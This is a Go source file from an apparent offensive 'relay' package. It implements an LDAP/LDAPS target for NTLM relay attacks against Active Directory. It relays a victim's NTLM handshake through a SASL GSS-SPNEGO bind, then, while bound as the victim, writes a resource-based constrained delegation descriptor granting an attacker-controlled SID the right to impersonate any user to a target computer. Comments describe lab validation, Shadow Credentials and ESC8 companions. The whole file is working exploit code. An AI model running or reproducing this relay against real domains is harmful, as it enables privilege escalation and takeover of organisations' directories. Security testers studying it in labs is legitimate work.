package relay

import (
	"bufio"
	"crypto/tls"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"strconv"
	"strings"
	"sync"
	"time"
)

// LDAPTarget is the second relay Target (after HTTPTarget): it drives a real
// Directory (LDAP/LDAPS) through the NTLM handshake using the victim's tokens
// via a SASL GSS-SPNEGO bind, then — while bound as the victim — performs a
// single privileged directory write. The canonical objective is RBCD: writing
// msDS-AllowedToActOnBehalfOfOtherIdentity on a target computer so an
// attacker-controlled principal can impersonate any user to it (S4U2Proxy).
//
// Unlike the HTTP target, LDAP is NOT an interactive "browse as the victim"
// leg: the value of an LDAP relay is the one-shot write executed on the bound
// connection the instant authentication completes (the relay window is short).
// So the attack runs inside Authenticate(); Hijacker() is intentionally not an
// interactive handle.
//
// HONESTY / SCOPE — what is verifiable here vs. lab-only:
//
//   - VERIFIABLE (pure-Go, unit- + in-process-server tested): the LDAP BER
//     framing, the SASL GSS-SPNEGO bind handshake (bindRequest #1 → Type-1,
//     saslBindInProgress + serverSaslCreds → Type-2, bindRequest #2 → Type-3,
//     bind success), the SID→binary encoding, and the RBCD security-descriptor
//     bytes + the modifyRequest that carries them.
//   - E2E-VERIFIED against real AD (GOAD, E2E Test 12 Nachtrag).
//     (a) A live DC accepting the relayed bind — proven against a real winterfell
//     DC with LDAP signing / channel binding NOT enforced (the relay has no session
//     key, so a hardened DC still rejects it; this is the LDAP analogue of EPA/SMB
//     signing). (b) The DC applying the msDS-AllowedToActOnBehalfOfOtherIdentity
//     (RBCD) write — proven: castelblack$ machine self-write landed and was
//     read-back-verified (exact ACE SID), then cleaned up. RBCD machine self-write
//     is default-permitted. (c) Shadow-Credentials (msDS-KeyCredentialLink,
//     shadowcred.go, MS-ADTS 2.2.20 blob) — the blob is now DC-ACCEPTED (verified +
//     cleaned) via a write-capable ticket, so it is DC-valid not just KAT-valid.
//     HONEST FINDING: machine SELF-write of msDS-KeyCredentialLink is default-DENIED
//     (INSUFF_ACCESS) — Shadow-Cred requires a principal with write access to the
//     target object, unlike RBCD self-write.
//
// The Kerberos-relay entry point (RelayAPReq in kerberos.go) reuses this target
// for the one-shot AP-REQ path (RBCD / Shadow-Credentials); ESC8 uses the
// separate HTTP-enrollment target in esc8.go.
type LDAPTarget struct {
	addr   string // host:port
	useTLS bool
	sni    string
	dial   LDAPDialFunc
	action ldapAction
	log    Logf

	mu            sync.Mutex
	conn          net.Conn
	br            *bufio.Reader
	msgID         uint32
	bound         bool
	lastSaslCreds []byte // serverSaslCreds from the most recent bind response
}

// LDAPDialFunc opens a connection to the directory (TLS-wrapped for ldaps).
type LDAPDialFunc func() (net.Conn, error)

// LDAPTargetOption configures an LDAPTarget.
type LDAPTargetOption func(*LDAPTarget)

// WithLDAPDialer injects a custom dialer (tests, or pivoted dialing).
func WithLDAPDialer(d LDAPDialFunc) LDAPTargetOption {
	return func(t *LDAPTarget) { t.dial = d }
}

// WithLDAPAction sets the privileged write executed once bound as the victim.
// With no action the target performs a bind-only relay (verifies the relay is
// viable without changing the directory).
func WithLDAPAction(a ldapAction) LDAPTargetOption {
	return func(t *LDAPTarget) { t.action = a }
}

// WithLDAPLog sets the logger used to report the action outcome.
func WithLDAPLog(l Logf) LDAPTargetOption {
	return func(t *LDAPTarget) {
		if l != nil {
			t.log = l
		}
	}
}

// NewLDAPTarget parses an ldap://host[:port] or ldaps://host[:port] URL and
// returns an LDAP relay target. Default ports are 389 (ldap) and 636 (ldaps).
func NewLDAPTarget(rawURL string, opts ...LDAPTargetOption) (*LDAPTarget, error) {
	scheme, hostport, ok := strings.Cut(rawURL, "://")
	if !ok {
		return nil, fmt.Errorf("relay: bad LDAP URL %q (want ldap[s]://host[:port])", rawURL)
	}
	scheme = strings.ToLower(scheme)
	useTLS := scheme == "ldaps"
	if scheme != "ldap" && !useTLS {
		return nil, fmt.Errorf("relay: unsupported LDAP scheme %q", scheme)
	}
	hostport = strings.TrimSuffix(hostport, "/")
	host := hostport
	if h, _, err := net.SplitHostPort(hostport); err == nil {
		host = h
	} else {
		if useTLS {
			hostport = net.JoinHostPort(hostport, "636")
		} else {
			hostport = net.JoinHostPort(hostport, "389")
		}
	}
	t := &LDAPTarget{
		addr:   hostport,
		useTLS: useTLS,
		sni:    host,
		log:    func(string, ...any) {},
	}
	for _, o := range opts {
		o(t)
	}
	if t.dial == nil {
		t.dial = defaultLDAPDialer(hostport, useTLS, host)
	}
	return t, nil
}

func defaultLDAPDialer(addr string, useTLS bool, sni string) LDAPDialFunc {
	return func() (net.Conn, error) {
		raw, err := net.DialTimeout("tcp", addr, 15*time.Second)
		if err != nil {
			return nil, err
		}
		if !useTLS {
			return raw, nil
		}
		// InsecureSkipVerify: internal DCs commonly present private-CA certs.
		// Rest-gap: no pinning; and LDAPS with channel binding enforced will
		// reject the relayed bind regardless (see type doc).
		tc := tls.Client(raw, &tls.Config{ServerName: sni, InsecureSkipVerify: true})
		if err := tc.Handshake(); err != nil {
			raw.Close()
			return nil, err
		}
		return tc, nil
	}
}

// nextMsgID returns the next LDAP messageID. Caller holds t.mu.
func (t *LDAPTarget) nextMsgID() int {
	t.msgID++
	return int(t.msgID)
}

// Negotiate implements Target: dial, send the SASL GSS-SPNEGO bind carrying the
// victim's Type-1, and return the target's Type-2 from serverSaslCreds.
func (t *LDAPTarget) Negotiate(type1 []byte) ([]byte, error) {
	t.mu.Lock()
	defer t.mu.Unlock()
	if t.conn != nil {
		return nil, fmt.Errorf("relay: LDAP target already negotiating")
	}
	conn, err := t.dial()
	if err != nil {
		return nil, fmt.Errorf("relay: dial LDAP %s: %w", t.addr, err)
	}
	t.conn = conn
	t.br = bufio.NewReader(conn)

	spnego := spnegoClientInit(type1)
	if _, err := t.sendRecvBind(spnego); err != nil {
		t.closeLocked()
		return nil, err
	}
	// The bind response for the first leg must be saslBindInProgress with the
	// server's SPNEGO(Type-2) in serverSaslCreds — sendRecvBind already parsed
	// and returned it.
	type2 := t.lastSaslCreds
	if type2 == nil {
		t.closeLocked()
		return nil, fmt.Errorf("relay: LDAP target returned no challenge (serverSaslCreds absent)")
	}
	ntlm, err := spnegoExtractNTLM(type2)
	if err != nil {
		t.closeLocked()
		return nil, fmt.Errorf("relay: LDAP serverSaslCreds: %w", err)
	}
	return ntlm, nil
}

// Authenticate implements Target: send the Type-3 on the same connection; on a
// successful bind, run the configured privileged write while bound.
func (t *LDAPTarget) Authenticate(type3 []byte) error {
	t.mu.Lock()
	defer t.mu.Unlock()
	if t.conn == nil {
		return fmt.Errorf("relay: LDAP authenticate before negotiate")
	}
	spnego := spnegoClientResp(type3)
	code, err := t.sendRecvBind(spnego)
	if err != nil {
		t.closeLocked()
		return err
	}
	if code != ldapResultSuccess {
		t.closeLocked()
		return fmt.Errorf("relay: LDAP target rejected relayed bind (resultCode %d)", code)
	}
	t.bound = true

	if t.action == nil {
		t.log("relay/ldap: bind as victim OK (no action configured — bind-only relay)")
		return nil
	}
	if err := t.runAction(); err != nil {
		// A failed objective is a failed relay: do not report success.
		t.closeLocked()
		return fmt.Errorf("relay: LDAP %s action failed: %w", t.action.Name(), err)
	}
	t.log("relay/ldap: %s", t.action.Success())
	return nil
}

// runAction sends the action's modifyRequest and checks the modifyResponse.
// Caller holds t.mu.
func (t *LDAPTarget) runAction() error {
	id := t.nextMsgID()
	msg := t.action.Build(id)
	if _, err := t.conn.Write(msg); err != nil {
		return fmt.Errorf("write modify: %w", err)
	}
	rid, op, content, err := readLDAPMessage(t.br)
	if err != nil {
		return fmt.Errorf("read modifyResponse: %w", err)
	}
	if rid != id {
		return fmt.Errorf("modifyResponse messageID %d != %d", rid, id)
	}
	if op != tagModifyResponse {
		return fmt.Errorf("expected modifyResponse (0x%02x), got 0x%02x", tagModifyResponse, op)
	}
	code, diag, err := parseLDAPResult(content)
	if err != nil {
		return err
	}
	if code != ldapResultSuccess {
		return fmt.Errorf("resultCode %d (%s)", code, diag)
	}
	return nil
}

// Hijacker implements Target. LDAP relays act at authentication time; there is
// no interactive hijack leg.
func (t *LDAPTarget) Hijacker() (Hijacker, error) {
	return nil, fmt.Errorf("relay: LDAP target has no interactive hijack (the privileged write runs at bind time)")
}

// Close implements Target.
func (t *LDAPTarget) Close() error {
	t.mu.Lock()
	defer t.mu.Unlock()
	return t.closeLocked()
}

func (t *LDAPTarget) closeLocked() error {
	t.bound = false
	if t.conn != nil {
		err := t.conn.Close()
		t.conn = nil
		t.br = nil
		return err
	}
	return nil
}

// sendRecvBind writes a bindRequest carrying spnegoToken and reads the bind
// response, returning its resultCode and stashing serverSaslCreds in
// t.lastSaslCreds. Caller holds t.mu.
func (t *LDAPTarget) sendRecvBind(spnegoToken []byte) (int, error) {
	id := t.nextMsgID()
	msg := buildBindRequest(id, spnegoToken)
	if _, err := t.conn.Write(msg); err != nil {
		return 0, fmt.Errorf("write bindRequest: %w", err)
	}
	rid, op, content, err := readLDAPMessage(t.br)
	if err != nil {
		return 0, fmt.Errorf("read bindResponse: %w", err)
	}
	if rid != id {
		return 0, fmt.Errorf("bindResponse messageID %d != %d", rid, id)
	}
	if op != tagBindResponse {
		return 0, fmt.Errorf("expected bindResponse (0x%02x), got 0x%02x", tagBindResponse, op)
	}
	code, sasl, err := parseBindResponse(content)
	if err != nil {
		return 0, err
	}
	t.lastSaslCreds = sasl
	return code, nil
}

// ---- LDAP BER framing ------------------------------------------------------

// LDAP protocolOp tags (context/application, constructed).
const (
	tagBindRequest    byte = 0x60 // [APPLICATION 0]
	tagBindResponse   byte = 0x61 // [APPLICATION 1]
	tagModifyRequest  byte = 0x66 // [APPLICATION 6]
	tagModifyResponse byte = 0x67 // [APPLICATION 7]

	tagSaslAuth       byte = 0xA3 // authentication CHOICE [3] SaslCredentials
	tagServerSaslResp byte = 0x87 // serverSaslCreds [7] (primitive)

	ldapResultSuccess            = 0
	ldapResultSaslBindInProgress = 14

	ldapSASLMechSPNEGO = "GSS-SPNEGO"
)

// berInt encodes a non-negative INTEGER as a DER INTEGER TLV.
func berInt(n int) []byte {
	if n == 0 {
		return derTLV(0x02, []byte{0})
	}
	var b []byte
	for n > 0 {
		b = append([]byte{byte(n & 0xff)}, b...)
		n >>= 8
	}
	if b[0]&0x80 != 0 { // keep it positive
		b = append([]byte{0x00}, b...)
	}
	return derTLV(0x02, b)
}

// berEnum encodes an ENUMERATED value.
func berEnum(n int) []byte { return derTLV(0x0A, []byte{byte(n)}) }

// berOctet encodes an OCTET STRING.
func berOctet(b []byte) []byte { return derTLV(0x04, b) }

// buildBindRequest builds an LDAPMessage carrying a SASL GSS-SPNEGO bindRequest.
func buildBindRequest(msgID int, spnegoToken []byte) []byte {
	version := berInt(3)  // LDAP v3
	name := berOctet(nil) // empty DN (SASL)
	mech := berOctet([]byte(ldapSASLMechSPNEGO))
	creds := berOctet(spnegoToken)
	sasl := derTLV(tagSaslAuth, append(mech, creds...)) // [3] { mechanism, credentials }
	op := derTLV(tagBindRequest, concat(version, name, sasl))
	return derTLV(0x30, append(berInt(msgID), op...))
}

// readLDAPMessage reads one LDAPMessage SEQUENCE off br and returns the
// messageID, the protocolOp tag, and the protocolOp content.
func readLDAPMessage(br *bufio.Reader) (msgID int, op byte, content []byte, err error) {
	seq, err := readBERElement(br)
	if err != nil {
		return 0, 0, nil, err
	}
	// seq is the full SEQUENCE TLV; strip its header.
	tag, body, rest, err := readTLV(seq)
	if err != nil {
		return 0, 0, nil, err
	}
	if tag != 0x30 || len(rest) != 0 {
		return 0, 0, nil, fmt.Errorf("relay: LDAP message not a single SEQUENCE")
	}
	// messageID INTEGER
	mtag, mID, after, err := readTLV(body)
	if err != nil {
		return 0, 0, nil, err
	}
	if mtag != 0x02 {
		return 0, 0, nil, fmt.Errorf("relay: LDAP messageID not INTEGER")
	}
	// protocolOp
	otag, ocontent, _, err := readTLV(after)
	if err != nil {
		return 0, 0, nil, err
	}
	return berDecodeInt(mID), otag, ocontent, nil
}

// readBERElement reads a single complete DER/BER element (tag + length + value)
// off br, honoring definite short/long form lengths.
func readBERElement(br *bufio.Reader) ([]byte, error) {
	tag, err := br.ReadByte()
	if err != nil {
		return nil, err
	}
	l0, err := br.ReadByte()
	if err != nil {
		return nil, err
	}
	out := []byte{tag, l0}
	length := int(l0)
	if l0&0x80 != 0 {
		nb := int(l0 & 0x7f)
		if nb == 0 || nb > 4 {
			return nil, fmt.Errorf("relay: LDAP bad length form")
		}
		lenBytes := make([]byte, nb)
		if _, err := io.ReadFull(br, lenBytes); err != nil {
			return nil, err
		}
		out = append(out, lenBytes...)
		length = 0
		for _, b := range lenBytes {
			length = length<<8 | int(b)
		}
	}
	if length < 0 || length > maxLDAPMsg {
		return nil, fmt.Errorf("relay: LDAP message too large (%d)", length)
	}
	body := make([]byte, length)
	if _, err := io.ReadFull(br, body); err != nil {
		return nil, err
	}
	return append(out, body...), nil
}

const maxLDAPMsg = 8 << 20 // 8 MiB cap

// parseBindResponse parses a BindResponse's content: resultCode ENUMERATED,
// matchedDN, diagnosticMessage, optional referral [3], optional serverSaslCreds
// [7]. Returns the resultCode and serverSaslCreds (nil if absent).
func parseBindResponse(content []byte) (code int, saslCreds []byte, err error) {
	// resultCode ENUMERATED
	tag, rc, rest, err := readTLV(content)
	if err != nil {
		return 0, nil, err
	}
	if tag != 0x0A {
		return 0, nil, fmt.Errorf("relay: bindResponse resultCode not ENUMERATED")
	}
	code = berDecodeInt(rc)
	// matchedDN, diagnosticMessage (two OCTET STRINGs), then optionals.
	for i := 0; i < 2 && len(rest) > 0; i++ {
		_, _, rest, err = readTLV(rest)
		if err != nil {
			return 0, nil, err
		}
	}
	for len(rest) > 0 {
		var t byte
		var c []byte
		t, c, rest, err = readTLV(rest)
		if err != nil {
			return 0, nil, err
		}
		if t == tagServerSaslResp {
			return code, c, nil
		}
	}
	return code, nil, nil
}

// parseLDAPResult parses a plain LDAPResult (resultCode, matchedDN, diagnostic).
func parseLDAPResult(content []byte) (code int, diag string, err error) {
	tag, rc, rest, err := readTLV(content)
	if err != nil {
		return 0, "", err
	}
	if tag != 0x0A {
		return 0, "", fmt.Errorf("relay: LDAPResult resultCode not ENUMERATED")
	}
	code = berDecodeInt(rc)
	// matchedDN
	if _, _, rest, err = readTLV(rest); err != nil {
		return code, "", nil
	}
	// diagnosticMessage
	if _, d, _, derr := readTLV(rest); derr == nil {
		diag = string(d)
	}
	return code, diag, nil
}

// berDecodeInt decodes a big-endian (possibly leading-zero) INTEGER/ENUM value.
func berDecodeInt(b []byte) int {
	n := 0
	for _, x := range b {
		n = n<<8 | int(x)
	}
	return n
}

func concat(parts ...[]byte) []byte {
	var out []byte
	for _, p := range parts {
		out = append(out, p...)
	}
	return out
}

// ---- SID + RBCD security descriptor ---------------------------------------

// encodeSID converts a string SID ("S-1-5-21-a-b-c-rid") to its binary form:
// revision(1) | subAuthCount(1) | identifierAuthority(6, big-endian) | N*
// subAuthority(4, little-endian).
func encodeSID(sid string) ([]byte, error) {
	parts := strings.Split(sid, "-")
	if len(parts) < 3 || parts[0] != "S" {
		return nil, fmt.Errorf("relay: bad SID %q", sid)
	}
	rev, err := strconv.ParseUint(parts[1], 10, 8)
	if err != nil {
		return nil, fmt.Errorf("relay: SID revision: %w", err)
	}
	auth, err := strconv.ParseUint(parts[2], 10, 48)
	if err != nil {
		return nil, fmt.Errorf("relay: SID authority: %w", err)
	}
	subs := parts[3:]
	if len(subs) > 15 {
		return nil, fmt.Errorf("relay: SID has too many sub-authorities")
	}
	out := make([]byte, 0, 8+4*len(subs))
	out = append(out, byte(rev), byte(len(subs)))
	var ab [8]byte
	binary.BigEndian.PutUint64(ab[:], auth)
	out = append(out, ab[2:]...) // 6-byte authority
	for _, s := range subs {
		v, err := strconv.ParseUint(s, 10, 32)
		if err != nil {
			return nil, fmt.Errorf("relay: SID sub-authority %q: %w", s, err)
		}
		var sb [4]byte
		binary.LittleEndian.PutUint32(sb[:], uint32(v))
		out = append(out, sb[:]...)
	}
	return out, nil
}

// Windows constants for the RBCD descriptor.
const (
	seDACLPresent    = 0x0004
	seSelfRelative   = 0x8000
	aceAccessAllowed = 0x00
	accessGenericAll = 0x10000000
	sidBuiltinAdmins = "S-1-5-32-544"
)

// buildRBCDDescriptor builds the self-relative SECURITY_DESCRIPTOR written to
// msDS-AllowedToActOnBehalfOfOtherIdentity: owner = Builtin Administrators, DACL
// = one ACCESS_ALLOWED ACE granting GENERIC_ALL to allowedSID (SDDL
// "O:BAD:(A;;GA;;;<SID>)"). Pure bytes — unit-tested for structure/offsets.
func buildRBCDDescriptor(allowedSID string) ([]byte, error) {
	owner, err := encodeSID(sidBuiltinAdmins)
	if err != nil {
		return nil, err
	}
	trustee, err := encodeSID(allowedSID)
	if err != nil {
		return nil, err
	}

	// ACCESS_ALLOWED_ACE: Header{Type(1),Flags(1),Size(2)} Mask(4) SID.
	aceSize := 8 + len(trustee)
	ace := make([]byte, 0, aceSize)
	ace = append(ace, aceAccessAllowed, 0x00)
	ace = appendU16(ace, uint16(aceSize))
	ace = appendU32(ace, accessGenericAll)
	ace = append(ace, trustee...)

	// ACL: Revision(1)=2, Sbz1(1), AclSize(2), AceCount(2), Sbz2(2), ACEs.
	aclSize := 8 + len(ace)
	acl := make([]byte, 0, aclSize)
	acl = append(acl, 0x02, 0x00)
	acl = appendU16(acl, uint16(aclSize))
	acl = appendU16(acl, 1) // one ACE
	acl = appendU16(acl, 0)
	acl = append(acl, ace...)

	// SECURITY_DESCRIPTOR (self-relative): Revision(1)=1, Sbz1(1), Control(2),
	// OffsetOwner(4), OffsetGroup(4), OffsetSacl(4), OffsetDacl(4), then owner
	// and DACL bodies. No group, no SACL.
	const headerLen = 20
	control := uint16(seSelfRelative | seDACLPresent)
	sd := make([]byte, 0, headerLen+len(owner)+len(acl))
	sd = append(sd, 0x01, 0x00)
	sd = appendU16(sd, control)
	offOwner := uint32(headerLen)
	offDacl := uint32(headerLen + len(owner))
	sd = appendU32(sd, offOwner) // OffsetOwner
	sd = appendU32(sd, 0)        // OffsetGroup (none)
	sd = appendU32(sd, 0)        // OffsetSacl (none)
	sd = appendU32(sd, offDacl)  // OffsetDacl
	sd = append(sd, owner...)
	sd = append(sd, acl...)
	return sd, nil
}

func appendU16(b []byte, v uint16) []byte {
	var t [2]byte
	binary.LittleEndian.PutUint16(t[:], v)
	return append(b, t[:]...)
}

func appendU32(b []byte, v uint32) []byte {
	var t [4]byte
	binary.LittleEndian.PutUint32(t[:], v)
	return append(b, t[:]...)
}

// ---- LDAP actions ----------------------------------------------------------

// ldapAction is a privileged directory write executed while bound as the victim.
type ldapAction interface {
	Name() string
	// Build returns the LDAPMessage (modifyRequest) for the given messageID.
	Build(msgID int) []byte
	// Success is the human-readable success line logged after the write.
	Success() string
}

// rbcdAction writes msDS-AllowedToActOnBehalfOfOtherIdentity on objectDN so
// allowedSID can act on behalf of any user to that computer (RBCD → S4U2Proxy).
type rbcdAction struct {
	objectDN   string
	allowedSID string
	sd         []byte
}

// NewRBCDAction builds an RBCD write action. The SID is the attacker-controlled
// principal (e.g. a machine account the operator created) that will be granted
// delegation to objectDN.
func NewRBCDAction(objectDN, allowedSID string) (ldapAction, error) {
	sd, err := buildRBCDDescriptor(allowedSID)
	if err != nil {
		return nil, err
	}
	if strings.TrimSpace(objectDN) == "" {
		return nil, fmt.Errorf("relay: RBCD needs a target object DN")
	}
	return &rbcdAction{objectDN: objectDN, allowedSID: allowedSID, sd: sd}, nil
}

func (a *rbcdAction) Name() string { return "rbcd" }

func (a *rbcdAction) Build(msgID int) []byte {
	attrType := berOctet([]byte("msDS-AllowedToActOnBehalfOfOtherIdentity"))
	vals := derTLV(0x31, berOctet(a.sd)) // SET OF value
	partial := derTLV(0x30, append(attrType, vals...))
	change := derTLV(0x30, append(berEnum(2), partial...)) // operation replace(2)
	changes := derTLV(0x30, change)                        // SEQUENCE OF change
	op := derTLV(tagModifyRequest, append(berOctet([]byte(a.objectDN)), changes...))
	return derTLV(0x30, append(berInt(msgID), op...))
}

func (a *rbcdAction) Success() string {
	return fmt.Sprintf("RBCD written: %s may now delegate to %s (msDS-AllowedToActOnBehalfOfOtherIdentity)", a.allowedSID, a.objectDN)
}

// Shadow-Credentials (msDS-KeyCredentialLink) is implemented in shadowcred.go
// (NewShadowCredAction → shadowCredAction), and the one-shot Kerberos relay path
// that drives these actions from a captured AP-REQ is in kerberos.go
// (LDAPTarget.RelayAPReq) with the mesh-facing capture bridge in
// kerberos_bridge.go. ESC8 (ADCS web enrollment) is in esc8.go.
